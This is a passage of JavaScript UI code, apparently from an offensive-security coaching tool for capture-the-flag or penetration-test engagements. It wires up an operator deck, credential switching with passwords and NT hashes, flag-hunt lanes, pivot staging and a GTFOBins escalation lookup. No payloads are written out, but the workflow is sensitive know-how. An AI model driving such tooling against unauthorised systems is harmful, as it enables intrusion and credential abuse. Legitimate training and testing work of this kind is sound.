        if (curPressed.indexOf(tok) >= 0) {
          nextTokens = allIps.slice();
        } else {
          nextTokens = [tok];
        }
      } else {
        var hostPressed = curPressed.filter(function (x) { return x.indexOf('/') < 0; });
        if (hostPressed.indexOf(tok) >= 0) {
          nextTokens = hostPressed.filter(function (x) { return x !== tok; });
          if (!nextTokens.length) nextTokens = [tok];
        } else {
          var wantMap = {};
          hostPressed.forEach(function (x) { wantMap[x] = true; });
          wantMap[tok] = true;
          nextTokens = allIps.filter(function (ip) { return !!wantMap[ip]; });
          if (!nextTokens.length) nextTokens = [tok];
        }
      }
      OBOL.store.update(function (eng) {
        eng.ui = eng.ui || {};
        eng.ui.sweepScopeByAction = eng.ui.sweepScopeByAction || {};
        eng.ui.sweepScopeByAction[actionId] = { sig: sig, tokens: nextTokens };
      }, 'ui');
      refreshCardSweep(card, actionId);
    });
    U.on(mount, 'click', '[data-sweep-quick]', function (e, t) {
      var bar = t.closest('.ns-sweep-bar');
      var card = t.closest('.ns-card');
      if (!bar || !card) return;
      var actionId = bar.getAttribute('data-sweep-action') || card.getAttribute('data-action');
      var sig = bar.getAttribute('data-sweep-sig') || '';
      var mode = t.getAttribute('data-sweep-quick');
      var listAttr = mode === 'pending' ? 'data-sweep-pending' : 'data-sweep-all';
      var nextTokens = (bar.getAttribute(listAttr) || '').split(',').filter(Boolean);
      if (!nextTokens.length) return;
      OBOL.store.update(function (eng) {
        eng.ui = eng.ui || {};
        eng.ui.sweepScopeByAction = eng.ui.sweepScopeByAction || {};
        eng.ui.sweepScopeByAction[actionId] = { sig: sig, tokens: nextTokens };
      }, 'ui');
      refreshCardSweep(card, actionId);
    });
    // Hero Operator Deck & Path Chooser interactive handlers
    function refreshHeroOperatorDeck() {
      var curDeckEl = mount.querySelector('#hero-op-deck');
      if (!curDeckEl) {
        OBOL.router.render();
        return;
      }
      var fx = freshCtx();
      var activeEng = OBOL.store.active() || {};
      var html = renderHeroOperatorDeck(fx.facts, fx.params, activeEng);
      if (!html) return;
      var holder = document.createElement('div');
      holder.innerHTML = html;
      var nextDeckEl = holder.firstElementChild;
      if (nextDeckEl && curDeckEl.parentNode) {
        curDeckEl.parentNode.replaceChild(nextDeckEl, curDeckEl);
      }
    }
    function pickDeckStep(stepEl) {
      var deckEl = stepEl.closest('#hero-op-deck'); if (!deckEl) return;
      Array.prototype.forEach.call(deckEl.querySelectorAll('.hero-op-step'), function (x) { x.classList.remove('active'); });
      stepEl.classList.add('active');
      _deckActiveStepId = stepEl.getAttribute('data-deck-step') || null;
      var cmdStr = stepEl.getAttribute('data-cmd') || (stepEl.querySelector('[data-copy]') && stepEl.querySelector('[data-copy]').getAttribute('data-copy')) || '';
      var locStr = stepEl.getAttribute('data-locus') || 'remote';
      var stepLabel = stepEl.getAttribute('data-step-label') || '';
      var stepNum = stepEl.getAttribute('data-step-num') || '';
      var mi = deckEl.querySelector('.hero-op-paste .move-ingest');
      if (mi) {
        mi.setAttribute('data-cmd', cmdStr);
        mi.setAttribute('data-locus', locStr);
      }
      var pasteTargetLbl = deckEl.querySelector('.hero-op-paste-step-target');
      if (pasteTargetLbl && (stepNum || stepLabel)) {
        pasteTargetLbl.textContent = 'Step ' + stepNum + (stepLabel ? ' · ' + stepLabel : '');
      }
    }
    U.on(mount, 'click', '[data-deck-toggle]', function (e) {
      if (e.target && e.target.closest('[data-deck-tab]')) return;
      var curEng = OBOL.store.active() || {};
      var nextOpen = !((curEng.ui || {}).operatorDeckOpen);
      OBOL.store.update(function (eng) {
        eng.ui = eng.ui || {};
        eng.ui.operatorDeckOpen = nextOpen;
      }, 'ui');
      refreshHeroOperatorDeck();
    });
    U.on(mount, 'keydown', '[data-deck-toggle]', function (e, t) {
      if (e.key === 'Enter' || e.key === ' ') {
        e.preventDefault();
        t.click();
      }
    });
    U.on(mount, 'click', '[data-deck-tab]', function (e, t) {
      if (e.stopPropagation) e.stopPropagation();
      var tabId = t.getAttribute('data-deck-tab');
      if (!tabId) return;
      _deckActiveStepId = null;
      OBOL.store.update(function (eng) {
        eng.ui = eng.ui || {};
        var curTab = eng.ui.operatorDeckTab || 'flags';
        if (eng.ui.operatorDeckOpen && curTab === tabId) {
          eng.ui.operatorDeckOpen = false;
        } else {
          eng.ui.operatorDeckOpen = true;
          eng.ui.operatorDeckTab = tabId;
        }
      }, 'ui');
      refreshHeroOperatorDeck();
    });
    U.on(mount, 'click', '[data-deck-lane]', function (e, t) {
      var laneId = t.getAttribute('data-deck-lane');
      var tabId = t.getAttribute('data-deck-tab-id') || (((OBOL.store.active() || {}).ui || {}).operatorDeckTab) || 'flags';
      if (!laneId) return;
      _deckActiveStepId = null;
      OBOL.store.update(function (eng) {
        eng.ui = eng.ui || {};
        eng.ui.operatorDeckOpen = true;
        eng.ui.operatorDeckTab = tabId;
        eng.ui.operatorDeckLane = eng.ui.operatorDeckLane || {};
        eng.ui.operatorDeckLane[tabId] = laneId;
      }, 'ui');
      refreshHeroOperatorDeck();
    });
    U.on(mount, 'click', '[data-deck-variant]', function (e, t) {
      if (e.stopPropagation) e.stopPropagation();
      var variantId = t.getAttribute('data-deck-variant');
      var laneId = t.getAttribute('data-lane-id') || '';
      var stepId = t.getAttribute('data-step-id') || '';
      if (!variantId || !laneId || !stepId) return;
      _deckActiveStepId = stepId;
      OBOL.store.update(function (eng) {
        eng.ui = eng.ui || {};
        eng.ui.deckVariantSel = eng.ui.deckVariantSel || {};
        eng.ui.deckVariantSel[laneId + ':' + stepId] = variantId;
      }, 'ui');
      refreshHeroOperatorDeck();
    });
    function switchDeckCredential(credId) {
      var activeEng = OBOL.store.active() || {};
      if (credId === 'none' || !credId) {
        if (OBOL.credbar && typeof OBOL.credbar.clear === 'function') {
          OBOL.credbar.clear(activeEng);
        } else if (OBOL.credbar && typeof OBOL.credbar.apply === 'function') {
          OBOL.credbar.apply(activeEng, null);
        } else if (OBOL.store && typeof OBOL.store.selectCredential === 'function') {
          OBOL.store.selectCredential(null);
        } else {
          OBOL.store.update(function (eng) {
            eng.params = eng.params || {};
            eng.params.username = '';
            eng.params.user = '';
            eng.params.password = '';
            eng.params.nthash = '';
            eng.params.credentialId = '';
          }, 'params');
        }
        if (OBOL.credbar && OBOL.credbar.render) OBOL.credbar.render();
        if (OBOL.ctxbar && OBOL.ctxbar.render) OBOL.ctxbar.render();
        if (OBOL.app && OBOL.app.renderSidebar) OBOL.app.renderSidebar();
        OBOL.router.render();
        return;
      }
      if (OBOL.credbar && typeof OBOL.credbar.apply === 'function') {
        OBOL.credbar.apply(activeEng, credId);
        if (OBOL.credbar.render) OBOL.credbar.render();
        if (OBOL.ctxbar && OBOL.ctxbar.render) OBOL.ctxbar.render();
        if (OBOL.router) OBOL.router.render();
        return;
      }
      var allCreds = (OBOL.credbar && typeof OBOL.credbar.list === 'function')
        ? OBOL.credbar.list(activeEng)
        : ((OBOL.creds && typeof OBOL.creds.gather === 'function') ? OBOL.creds.gather(activeEng) : []);
      var found = allCreds.filter(function (c) {
        var cid = c.id || (OBOL.creds && OBOL.creds.keyOf ? OBOL.creds.keyOf(c) : '');
        var cKey = (OBOL.creds && OBOL.creds.keyOf) ? OBOL.creds.keyOf(c) : '';
        return cid === credId || cKey === credId || String(c.user || c.username || '') === credId;
      })[0];
      if (found && OBOL.creds && typeof OBOL.creds.activate === 'function') {
        OBOL.creds.activate(found);
        return;
      }
      if (OBOL.store && typeof OBOL.store.selectCredential === 'function') {
        try { OBOL.store.selectCredential(credId); } catch (err) {}
        if (OBOL.credbar && OBOL.credbar.render) OBOL.credbar.render();
        if (OBOL.ctxbar && OBOL.ctxbar.render) OBOL.ctxbar.render();
        if (OBOL.router) OBOL.router.render();
      }
    }
    U.on(mount, 'click', '[data-deck-cred]', function (e, t) {
      switchDeckCredential(t.getAttribute('data-deck-cred'));
    });
    U.on(mount, 'change', '[data-deck-cred-select]', function (e, t) {
      switchDeckCredential(t.value);
    });
    U.on(mount, 'click', '[data-open-deck-action]', function (e, t) {
      if (e.stopPropagation) e.stopPropagation();
      var actionId = t.getAttribute('data-open-deck-action') || '';
      var mapEntry = (OBOL.pathChooser && OBOL.pathChooser.ACTION_TO_DECK && OBOL.pathChooser.ACTION_TO_DECK[actionId]) || null;
      var tabId = null, laneId = null;
      if (typeof mapEntry === 'string') {
        var parts = mapEntry.split(':');
        tabId = parts[0] || null;
        laneId = parts[1] || null;
      } else if (mapEntry && typeof mapEntry === 'object') {
        tabId = mapEntry.tab || mapEntry.tabId || null;
        laneId = mapEntry.lane || mapEntry.laneId || null;
      }
      if (OBOL.pathChooser && typeof OBOL.pathChooser.buildDeck === 'function') {
        var fx = freshCtx();
        var d = OBOL.pathChooser.buildDeck(fx.facts, fx.params, OBOL.store.active() || {});
        if (d && d.tabs) {
          if (!tabId) {
            for (var ti = 0; ti < d.tabs.length; ti++) {
              var tb = d.tabs[ti];
              var ln = (tb.lanes || []).filter(function (l) { return l.actionId === actionId || l.id === actionId; })[0];
              if (ln) { tabId = tb.id; laneId = ln.id; break; }
            }
          }
          if (tabId === 'flags') {
            var fTab = d.tabs.filter(function (t0) { return t0.id === 'flags'; })[0];
            if (fTab && fTab.lanes) {
              var bothReady = fTab.lanes.filter(function (l0) { return l0.id === 'both-flags-onhost' && l0.status === 'ready'; })[0];
              var userReady = fTab.lanes.filter(function (l0) { return l0.id === 'user-onhost-proof' && l0.status === 'ready'; })[0];
              var mappedLane = fTab.lanes.filter(function (l0) { return l0.id === laneId; })[0];
              if (actionId === 'flag-hunt-root-windows' && bothReady) {
                laneId = bothReady.id;
              } else if (actionId === 'flag-hunt-windows' && (userReady || bothReady)) {
                laneId = (bothReady && d.needsBothFlagsOnHost) ? bothReady.id : (userReady ? userReady.id : bothReady.id);
              } else if (!mappedLane || mappedLane.status === 'locked') {
                var firstReady = fTab.lanes.filter(function (l0) { return l0.status === 'ready'; })[0];
                if (firstReady) laneId = firstReady.id;
              }
            }
          }
        }
      }
      _deckActiveStepId = null;
      OBOL.store.update(function (eng) {
        eng.ui = eng.ui || {};
        eng.ui.operatorDeckOpen = true;
        if (tabId) eng.ui.operatorDeckTab = tabId;
        if (tabId && laneId) {
          eng.ui.operatorDeckLane = eng.ui.operatorDeckLane || {};
          eng.ui.operatorDeckLane[tabId] = laneId;
        }
      }, 'ui');
      refreshHeroOperatorDeck();
      var deckEl = mount.querySelector('#hero-op-deck');
      if (deckEl && deckEl.scrollIntoView) {
        try { deckEl.scrollIntoView({ behavior: 'smooth', block: 'nearest' }); }
        catch (err) { deckEl.scrollIntoView(); }
      }
    });
    U.on(mount, 'click', '[data-deck-param]', function (e, t) {
      if (e.stopPropagation) e.stopPropagation();
      var key = t.getAttribute('data-deck-param');
      var val = t.getAttribute('data-deck-param-val');
      var jsonRaw = t.getAttribute('data-deck-param-json');
      if (!key) return;
      OBOL.store.update(function (eng) {
        eng.ui = eng.ui || {};
        eng.ui.deckParams = eng.ui.deckParams || {};
        if (jsonRaw) {
          try {
            var patch = JSON.parse(jsonRaw);
            Object.keys(patch).forEach(function (k) { eng.ui.deckParams[k] = patch[k]; });
          } catch (err) {
            eng.ui.deckParams[key] = val;
          }
        } else {
          eng.ui.deckParams[key] = val;
          if (key === 'smb_share') eng.ui.deckParams.smb_preset = '';
        }
      }, 'ui');
      refreshHeroOperatorDeck();
    });
    U.on(mount, 'input', '[data-deck-param-input]', function (e, t) {
      var key = t.getAttribute('data-deck-param-input');
      if (!key) return;
      var val = t.value || '';
      OBOL.store.update(function (eng) {
        eng.ui = eng.ui || {};
        eng.ui.deckParams = eng.ui.deckParams || {};
        eng.ui.deckParams[key] = val;
        eng.ui.deckParams.smb_preset = '';
      }, 'ui');
      var stepEl = t.closest('[data-deck-step]');
      if (!stepEl || !OBOL.pathChooser || typeof OBOL.pathChooser.buildDeck !== 'function') return;
      var stepId = stepEl.getAttribute('data-deck-step');
      var fx = freshCtx();
      var engNow = OBOL.store.active() || {};
      var credKey = (engNow.ui && typeof engNow.ui.operatorDeckCredKey === 'string') ? engNow.ui.operatorDeckCredKey : null;
      var deckParams = Object.assign({}, fx.params);
      if (credKey) {
        var cParts = credKey.split('|');
        deckParams.user = cParts[0] || '';
        deckParams.username = cParts[0] || '';
        if (cParts[1]) deckParams.domain = cParts[1];
        if (cParts[2] === 'password' && cParts[3]) {
          deckParams.password = cParts[3];
          deckParams.nthash = '';
          deckParams.dahash = '';
        } else if (cParts[2] === 'nthash' && cParts[3]) {
          deckParams.nthash = cParts[3];
          deckParams.password = '';
        }
      }
      var liveDeck = OBOL.pathChooser.buildDeck(fx.facts, deckParams, engNow);
      var foundStep = null;
      (liveDeck.tabs || []).forEach(function (tb) {
        (tb.lanes || []).forEach(function (ln) {
          (ln.steps || []).forEach(function (st) {
            if (st.id === stepId) foundStep = st;
          });
        });
      });
      if (foundStep) {
        var newCmd = foundStep.command || '';
        stepEl.setAttribute('data-cmd', newCmd);
        var codeEl = stepEl.querySelector('.cmd-run-code');
        if (codeEl) codeEl.textContent = newCmd;
        Array.prototype.forEach.call(stepEl.querySelectorAll('[data-copy]'), function (cp) { cp.setAttribute('data-copy', newCmd); });
        var pasteBtn = stepEl.querySelector('[data-deck-paste-step]');
        if (pasteBtn) pasteBtn.setAttribute('data-cmd', newCmd);
        (foundStep.fillInputs || []).forEach(function (fi) {
          var inp = stepEl.querySelector('[data-deck-param-input="' + fi.key + '"]');
          if (inp && inp !== t) inp.setAttribute('placeholder', fi.placeholder || '');
        });
        Array.prototype.forEach.call(stepEl.querySelectorAll('[data-deck-param="smb_preset"]'), function (b) {
          b.classList.remove('active');
          b.setAttribute('aria-pressed', 'false');
        });
      }
    });
    U.on(mount, 'click', '[data-deck-step]', function (e, t) {
      if (e.target.closest('.cmd-fill') || e.target.closest('.hero-op-fill-input') || e.target.closest('[data-deck-param]') || e.target.closest('[data-deck-variant]') || e.target.closest('[data-deck-paste-step]')) return;
      pickDeckStep(t);
    });
    U.on(mount, 'keydown', '[data-deck-step]', function (e, t) {
      if ((e.key === 'Enter' || e.key === ' ') && !e.target.closest('button, input')) {
        e.preventDefault();
        pickDeckStep(t);
      }
    });
    U.on(mount, 'click', '[data-deck-paste-step]', function (e, t) {
      if (e.stopPropagation) e.stopPropagation();
      var stepEl = t.closest('[data-deck-step]');
      if (stepEl) pickDeckStep(stepEl);
      var cmd = t.getAttribute('data-cmd') || (stepEl && stepEl.getAttribute('data-cmd')) || '';
      var actionId = t.getAttribute('data-action') || t.getAttribute('data-action-id') || '';
      var locus = t.getAttribute('data-locus') || (stepEl && stepEl.getAttribute('data-locus')) || 'remote';
      var label = t.getAttribute('data-step-label') || 'Operator Deck Step';
      var fx = freshCtx();
      var target = t.getAttribute('data-target-ip') || (fx.params && (fx.params.target || fx.params.dc_ip)) || '';
      if (OBOL.quickpaste && typeof OBOL.quickpaste.open === 'function') {
        OBOL.quickpaste.open({
          command: cmd,
          actionId: actionId,
          locus: locus,
          label: label,
          target: target
        });
      }
    });
    function pickPcStep(stepEl) {
      var card = stepEl.closest('.ns-card'); if (!card) return;
      Array.prototype.forEach.call(card.querySelectorAll('.ns-pc-step'), function (x) { x.classList.remove('active'); });
      stepEl.classList.add('active');
      nsSel.id = card.getAttribute('data-action') || nsSel.id;
      nsSel.idx = parseInt(stepEl.getAttribute('data-cmd-index'), 10) || 0;
      nsSel.locus = stepEl.getAttribute('data-locus') || 'remote';
      var mi = card.querySelector('.move-ingest');
      if (mi) mi.setAttribute('data-cmd', stepEl.getAttribute('data-cmd') || (stepEl.querySelector('[data-copy]') && stepEl.querySelector('[data-copy]').getAttribute('data-copy')) || '');
      refreshCardPrep(card);
      repaintCanvas();
    }
    function refreshCardPathChooser(card) {
      if (!card) return;
      var actionId = card.getAttribute('data-action');
      var fx = freshCtx();
      var m = moveById(fx.pack, actionId, fx);
      if (!m || !(OBOL.pathChooser && OBOL.pathChooser.build)) return;
      var activeEng = OBOL.store.active() || {};
      var dirs = OBOL.workspace.tokens(activeEng);
      var filled = OBOL.command.fillAll(m, fx.facts, { params: fx.params, profile: activeEng.profile, workspace: dirs });
      var pc = OBOL.pathChooser.build(m, fx.facts, fx.params, filled, activeEng);
      if (!pc) return;
      var pcOpen = !!(activeEng.ui && activeEng.ui.pathChooserOpen);
      if (pcOpen && pc.selectedLane && pc.selectedLane.steps && pc.selectedLane.steps.length) {
        var nextStep = pc.selectedLane.steps.filter(function (s) { return !s.done; })[0] || pc.selectedLane.steps[0];
        if (nextStep) {
          nsSel.id = actionId;
          nsSel.idx = nextStep.cmdIndex;
          nsSel.locus = nextStep.locus || 'remote';
        }
      }
      var wrap = card.querySelector('.ns-pc-wrap');
      if (wrap) {
        var holder = document.createElement('div');
        holder.innerHTML = renderPathChooserRegion(m, pc, pcOpen, nsSel.idx);
        var nextWrap = holder.firstElementChild;
        if (nextWrap) wrap.parentNode.replaceChild(nextWrap, wrap);
      }
      var tgl = card.querySelector('.ns-toggle');
      var cmds = card.querySelector('.ns-cmds');
      if (pcOpen) {
        if (tgl) tgl.setAttribute('hidden', '');
        if (cmds) cmds.setAttribute('hidden', '');
        var activeStepEl = card.querySelector('.ns-pc-step.active') || card.querySelector('.ns-pc-step');
        var mi = card.querySelector('.move-ingest');
        if (mi && activeStepEl) mi.setAttribute('data-cmd', activeStepEl.getAttribute('data-cmd') || '');
      } else {
        if (tgl) tgl.removeAttribute('hidden');
        if (cmds) cmds.removeAttribute('hidden');
        syncCardLocus(card, nsSel.locus);
      }
      repaintCanvas();
    }
    U.on(mount, 'click', '[data-pc-toggle]', function (e, t) {
      var card = t.closest('.ns-card'); if (!card) return;
      var curEng = OBOL.store.active() || {};
      var nextOpen = !((curEng.ui || {}).pathChooserOpen);
      OBOL.store.update(function (eng) {
        eng.ui = eng.ui || {};
        eng.ui.pathChooserOpen = nextOpen;
      }, 'ui');
      refreshCardPathChooser(card);
    });
    U.on(mount, 'keydown', '[data-pc-toggle]', function (e, t) {
      if (e.key === 'Enter' || e.key === ' ') {
        e.preventDefault();
        t.click();
      }
    });
    U.on(mount, 'click', '[data-pc-group]', function (e, t) {
      var card = t.closest('.ns-card'); if (!card) return;
      var actionId = t.getAttribute('data-action') || card.getAttribute('data-action');
      var groupId = t.getAttribute('data-pc-group');
      OBOL.store.update(function (eng) {
        eng.ui = eng.ui || {};
        eng.ui.pathChooserOpen = true;
        eng.ui.pathChooserSel = eng.ui.pathChooserSel || {};
        eng.ui.pathChooserSel[actionId] = { groupId: groupId, laneId: null };
      }, 'ui');
      refreshCardPathChooser(card);
    });
    U.on(mount, 'click', '[data-pc-lane]', function (e, t) {
      var card = t.closest('.ns-card'); if (!card) return;
      var actionId = t.getAttribute('data-action') || card.getAttribute('data-action');
      var groupId = t.getAttribute('data-pc-group');
      var laneId = t.getAttribute('data-pc-lane');
      OBOL.store.update(function (eng) {
        eng.ui = eng.ui || {};
        eng.ui.pathChooserOpen = true;
        eng.ui.pathChooserSel = eng.ui.pathChooserSel || {};
        eng.ui.pathChooserSel[actionId] = { groupId: groupId, laneId: laneId };
      }, 'ui');
      refreshCardPathChooser(card);
    });
    U.on(mount, 'click', '.ns-pc-step', function (e, t) {
      if (e.target.closest('.cmd-fill')) return;
      pickPcStep(t);
    });
    U.on(mount, 'keydown', '.ns-pc-step', function (e, t) {
      if ((e.key === 'Enter' || e.key === ' ') && !e.target.closest('button, input')) {
        e.preventDefault();
        pickPcStep(t);
      }
    });
    // pick a command row → it drives the canvas field notes (mouse or keyboard)
    function pickCmd(t) {
      var card = t.closest('.ns-card'); if (!card) return;
      Array.prototype.forEach.call(card.querySelectorAll('.ns-cmd'), function (x) { x.classList.remove('active'); });
      t.classList.add('active');
      nsSel.idx = parseInt(t.getAttribute('data-cmd-index'), 10) || 0;
      nsSel.userCmd = true;
      var rowLoc = t.getAttribute('data-locus');
      if (rowLoc) nsSel.locus = rowLoc;
      var lead = t;
      var mi = card.querySelector('.move-ingest');
      if (mi && lead) {
        mi.setAttribute('data-cmd', lead.getAttribute('data-cmd') || (lead.querySelector('[data-copy]') && lead.querySelector('[data-copy]').getAttribute('data-copy')) || '');
        if (rowLoc) mi.setAttribute('data-locus', rowLoc);
      }
      repaintCanvas();
    }
    U.on(mount, 'click', '.ns-cmd', function (e, t) {
      if (e.target.closest('.cmd-fill') || e.target.closest('[data-toggle-socks]')) return;
      pickCmd(t);
    });
    U.on(mount, 'keydown', '.ns-cmd', function (e, t) {
      if ((e.key === 'Enter' || e.key === ' ') && !e.target.closest('button, input')) { e.preventDefault(); pickCmd(t); }
    });

    function clearAutoFocusNotice() {
      _autoFocusSwitchNotice = null;
      OBOL.store.update(function (eng) {
        if (eng && eng.ui && eng.ui.lastAutoFocusSwitch) delete eng.ui.lastAutoFocusSwitch;
      }, 'ui');
    }
    function resetSelectionForTargetSwitch(nextTargetIp) {
      nsSel.userCmd = false;
      nsSel.manualMethodStep = -1;
      nsSel.batchSelected = false;
      nsSel.individualCredFocus = null;
      nsSel.individualCredTarget = null;
      OBOL.store.update(function (eng) {
        clearForeignMethodStepPins(eng, nextTargetIp || '');
      }, 'ui');
    }
    U.on(mount, 'click', '[data-autofocus-back]', function (e, t) {
      var backIp = t.getAttribute('data-autofocus-back') || '';
      clearAutoFocusNotice();
      resetSelectionForTargetSwitch(backIp);
      if (backIp && OBOL.store.setActiveTarget) OBOL.store.setActiveTarget(backIp);
      if (OBOL.ctxbar && OBOL.ctxbar.render) OBOL.ctxbar.render();
      OBOL.router.render();
    });
    U.on(mount, 'click', '[data-autofocus-dismiss]', function () {
      clearAutoFocusNotice();
      OBOL.router.render();
    });
    U.on(mount, 'click', '[data-switch-target-callout]', function (e, t) {
      var nextIp = t.getAttribute('data-switch-target-callout') || '';
      if (!nextIp) return;
      clearAutoFocusNotice();
      resetSelectionForTargetSwitch(nextIp);
      if (OBOL.store.setActiveTarget) OBOL.store.setActiveTarget(nextIp);
      if (OBOL.ctxbar && OBOL.ctxbar.render) OBOL.ctxbar.render();
      OBOL.router.render();
    });

    // Target focus selector (multi-target engagements: dropdown + pills)
    U.on(mount, 'change', '#coach-target-select', function (e, t) {
      var tid = t.value ? t.value.trim() : null;
      clearAutoFocusNotice();
      resetSelectionForTargetSwitch(tid || '');
      if (OBOL.store.setActiveTarget) OBOL.store.setActiveTarget(tid);
      if (OBOL.ctxbar && OBOL.ctxbar.render) OBOL.ctxbar.render();
      OBOL.router.render();
    });
    U.on(mount, 'click', '.btn-target-pill', function (e, t) {
      var tid = t.getAttribute('data-tid') || null;
      clearAutoFocusNotice();
      resetSelectionForTargetSwitch(tid || '');
      if (OBOL.store.setActiveTarget) OBOL.store.setActiveTarget(tid);
      if (OBOL.ctxbar && OBOL.ctxbar.render) OBOL.ctxbar.render();
      OBOL.router.render();
    });

    // copy buttons
    U.on(mount, 'click', '.rail-flag-val', function (e, t) {
      U.copy(t.getAttribute('data-copy'), t).then(function (ok) { U.toast(ok ? 'Flag copied' : 'Copy failed', ok ? '' : 'err'); });
    });
    U.on(mount, 'click', '.btn-copy', function (e, t) {
      var deckStep = t.closest('.hero-op-step');
      if (deckStep) pickDeckStep(deckStep);
      var pcStep = t.closest('.ns-pc-step');
      if (pcStep) pickPcStep(pcStep);
      var cmdRow = t.closest('.ns-cmd');
      if (cmdRow) pickCmd(cmdRow);
      var card = t.closest('.ns-card');
      var copiedCmd = t.getAttribute('data-copy') || (t.closest('[data-copy]') && t.closest('[data-copy]').getAttribute('data-copy')) || '';
      if (deckStep && copiedCmd && OBOL.ingest && typeof OBOL.ingest.setLastCopied === 'function') {
        var deckPasteBtn = deckStep.querySelector('[data-deck-paste-step]');
        var deckEl = deckStep.closest('#hero-op-deck');
        var deckIngest = deckEl && deckEl.querySelector('.hero-op-paste .move-ingest');
        var deckGo = deckIngest && deckIngest.querySelector('.mi-go');
        OBOL.ingest.setLastCopied({
          command: copiedCmd,
          actionId: (deckPasteBtn && (deckPasteBtn.getAttribute('data-action') || deckPasteBtn.getAttribute('data-action-id'))) || (deckIngest && deckIngest.getAttribute('data-action')) || '',
          target: (deckPasteBtn && deckPasteBtn.getAttribute('data-target-ip')) || (deckGo && deckGo.getAttribute('data-target-ip')) || '',
          locus: deckStep.getAttribute('data-locus') || 'remote'
        });
      } else if (card && copiedCmd && OBOL.ingest && typeof OBOL.ingest.setLastCopied === 'function') {
        var goBtn = card.querySelector('.mi-go');
        var copyMove = moveById(OBOL.packs.actions(), card.getAttribute('data-action') || '', freshCtx());
        var copyObj = copyMove && copyMove.commands && copyMove.commands[nsSel.idx];
        OBOL.ingest.setLastCopied({
          command: copiedCmd,
          actionId: card.getAttribute('data-action') || '',
          target: (goBtn && goBtn.getAttribute('data-target-ip')) || '',
          locus: nsSel.locus || 'remote', commandObj: copyObj
        });
      } else if (t.closest('.ns-mass-sweep-banner') && copiedCmd && OBOL.ingest && typeof OBOL.ingest.setLastCopied === 'function') {
        var bannerEl = t.closest('.ns-mass-sweep-banner');
        OBOL.ingest.setLastCopied({
          command: copiedCmd,
          actionId: 'validate-credential',
          target: t.getAttribute('data-target-ip') || (bannerEl && (bannerEl.getAttribute('data-sweep-targets') || '').split(',')[0]) || '',
          locus: 'remote'
        });
      }
      var copyToastMsg = t.getAttribute('data-copy-toast') || (t.classList.contains('ns-flag-copy') ? 'Flag copied' : 'Command copied');
      U.copy(copiedCmd, t).then(function (ok) { U.toast(ok ? copyToastMsg : 'Copy failed', ok ? '' : 'err'); });
    });
    // pivot staging guide: tick a step done (in place, so the open guide and scroll are preserved)
    U.on(mount, 'click', '[data-stage]', function (e, t) {
      var id = t.getAttribute('data-stage'), i = t.getAttribute('data-stage-i'), key = 'obol.stage:' + id + ':' + i;
      var was; try { was = localStorage.getItem(key) === '1'; localStorage.setItem(key, was ? '0' : '1'); } catch (x) { was = false; }
      var on = !was;
      t.setAttribute('aria-checked', on ? 'true' : 'false');
      t.innerHTML = on ? OBOL.ic('check') : '';
      var li = t.closest('.stage-step'); if (li) li.classList.toggle('done', on);
    });
    U.on(mount, 'click', '.cmd-miss-cmd', function (e, t) {
      U.copy(t.getAttribute('data-copy'), t).then(function (ok) { U.toast(ok ? 'Install command copied' : 'Copy failed', ok ? '' : 'err'); });
    });
    // inline code chips inside a field note (fmtNote `backtick` spans): click to copy the exact text.
    U.on(mount, 'click', '.ns-ic', function (e, t) {
      U.copy(t.getAttribute('data-copy'), t).then(function (ok) { U.toast(ok ? 'Copied' : 'Copy failed', ok ? '' : 'err'); });
    });
    // inline free-text token fill ({{command}} etc.): substitute live into the command + copy button.
    U.on(mount, 'input', '.cmd-fill', function (e, t) {
      var cmd = t.closest('.ns-cmd') || t.closest('.ns-pc-step') || t.closest('.hero-op-step') || t.closest('.cmd'); if (!cmd) return;
      var out = cmd.getAttribute('data-tmpl') || '';
      Array.prototype.forEach.call(cmd.querySelectorAll('.cmd-fill'), function (inp) {
        var val = (inp.value || '').trim() || (inp.getAttribute('data-def') || '');
        if (!val) return;
        var tok = inp.getAttribute('data-tok') || '';
        if (tok === 'staged_b64' && val !== (inp.getAttribute('data-def') || '')) {
          val = val.replace(/^.*?OBOL_STAGE_B64(?:\[[^\]]*\])?=/i, '').replace(/\s+/g, '');
        }
        var ph = '{{' + tok + '}}';
        var pos = out.indexOf(ph);
        if (pos >= 0 && pos > 0 && (out.charAt(pos - 1) === "'" || out.charAt(pos - 1) === '"')) {
          var q = out.charAt(pos - 1);
          var safe = q === "'" ? val.replace(/'/g, "'\\''") : val.replace(/(["\\$`])/g, '\\$1');
          out = out.split(ph).join(safe);
        } else {
          out = out.split(ph).join(val);
        }
      });
      var code = cmd.querySelector('.cmd-run-code') || cmd.querySelector('.cmd-run code'); if (code) code.textContent = out;
      var copy = cmd.querySelector('.btn-copy'); if (copy) copy.setAttribute('data-copy', out);
      var cmdRowWrap = cmd.querySelector('.ns-pc-cmd-row') || cmd.querySelector('.hero-op-cmd-row'); if (cmdRowWrap) cmdRowWrap.setAttribute('data-copy', out);
      var deckPaste = cmd.querySelector('[data-deck-paste-step]'); if (deckPaste) deckPaste.setAttribute('data-cmd', out);
      cmd.setAttribute('data-cmd', out);
      if (cmd.classList.contains('active')) {
        var card = cmd.closest('.ns-card');
        var mi = (card && card.querySelector('.move-ingest')) || (cmd.closest('#hero-op-deck') && cmd.closest('#hero-op-deck').querySelector('.hero-op-paste .move-ingest'));
        if (mi) mi.setAttribute('data-cmd', out);
      }
    });
    // GTFOBins live lookup: type a binary, get its exact escape for this move's context (sudo / SUID).
    U.on(mount, 'input', '.ns-gtfo-input', function (e, t) {
      var box = t.closest('.ns-gtfo-lookup'); box = box && box.querySelector('.ns-gtfo-result'); if (!box) return;
      var val = (t.value || '').trim(), ctx = t.getAttribute('data-ctx') || 'sudo';
      if (!val) { box.innerHTML = ''; return; }
      var r = OBOL.resolve && OBOL.resolve.gtfoLookup ? OBOL.resolve.gtfoLookup(val, ctx) : null;
      box.innerHTML = (r && r.known) ? nsGtfoRow(r)
        : '<div class="ns-gtfo-none">GTFOBins has no entry for <code>' + esc(val) + '</code>. Check the spelling, or this one may escalate a different way.</div>';
    });
    // scope lens: persist the choice and re-render the coach at the new syllabus level
    U.on(mount, 'click', '.lens-opt', function (e, t) {
      var v = t.getAttribute('data-lens'); if (!v) return;
      lensSet(v);
      OBOL.router.render();
    });
    // campaign playbook selector
    var campSel = mount.querySelector('#coach-campaign-select');
    if (campSel) {
      campSel.addEventListener('change', function () {
        campaignSet(campSel.value);
        OBOL.router.render();
      });
    }
    // Anatomy pillar tab switcher (zero-scroll neurodivergent navigation)
    // "See It Run" toggle: flip this card's example terminal and remember the choice for every card.
    U.on(mount, 'click', '[data-ex-toggle]', function (e, t) {
      var wrap = t.closest('.ns-ex'); if (!wrap) return;
